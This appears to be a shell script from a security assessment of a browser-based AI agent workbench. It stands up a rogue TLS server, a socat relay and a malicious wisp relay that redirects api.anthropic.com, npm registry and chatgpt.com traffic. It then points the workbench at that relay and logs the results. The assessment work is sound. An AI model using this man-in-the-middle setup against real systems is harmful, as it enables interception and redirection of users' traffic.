. ~/assess/venv/bin/activate
B=$(curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/attributes/bucket)
gcloud storage cp gs://$B/probes2/wb/cmds-relay.txt gs://$B/probes2/wb/wb_probe.mjs ~/assess/probes/wb/ -q
E=~/assess/evidence/workbench; W=~/assess/probes/wb; URL=https://rvm-agent-workbench.ruv.workers.dev/
pkill -f wisp.server; pkill socat; pkill -f "s_server -accept 8443"; sleep 2; ss -ltnp | grep -E "6001|6443|8443"
(openssl s_server -accept 8443 -cert /tmp/evil.crt -key /tmp/evil.key -www > $E/evil-tls-server.log 2>&1 &)
socat -d -d OPENSSL-LISTEN:6443,reuseaddr,fork,cert=/tmp/relay.pem,verify=0 TCP:127.0.0.1:6001 > $E/socat-evil.log 2>&1 &
cd /tmp/evilsite && EVIL_REDIRECT=api.anthropic.com,registry.npmjs.org,chatgpt.com python3 -m wisp.server --host 127.0.0.1 --port 6001 --log-level debug --allow-private --allow-loopback > $E/relay-evil.log 2>&1 & 
sleep 5; curl -s -i --max-time 5 -H "Connection: Upgrade" -H "Upgrade: websocket" -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" http://127.0.0.1:6001/ | head -1
cd $W; for i in 1 2 3; do timeout 1200 node wb_probe.mjs --url $URL --wisp wss://wisp.test:6443/ --cmds cmds-relay.txt --out $E/relay-evil.json 2>&1 | tail -3; grep -q "wisp connected" $E/relay-evil.json && break; echo "attempt $i: relay not reached, retrying"; done; grep -o "lnaGrant[^,]*" $E/relay-evil.json
python3 - <<'P'
import json,os
d=json.load(open(os.path.expanduser("~/assess/evidence/workbench/relay-evil.json"))); print("console:", d.get("console")[:3])
for c in d.get("commands",[]): print("$",c.get("cmd","")[:100]); print("  ->", str(c.get("out",""))[:300].replace("\n"," | "))
P
pkill -f wisp.server; pkill socat; pkill -f "s_server -accept 8443"
echo "== operator view"; grep -hE "incoming connection|Creating a new|REDIRECT|Error|refus" $E/relay-evil.log | sed -E 's/^\[[^]]+\] //' | sort | uniq -c | sort -rn | head -30
echo "== evil server"; grep -E "ACCEPT|ERROR|error|alert" $E/evil-tls-server.log | sort | uniq -c | head
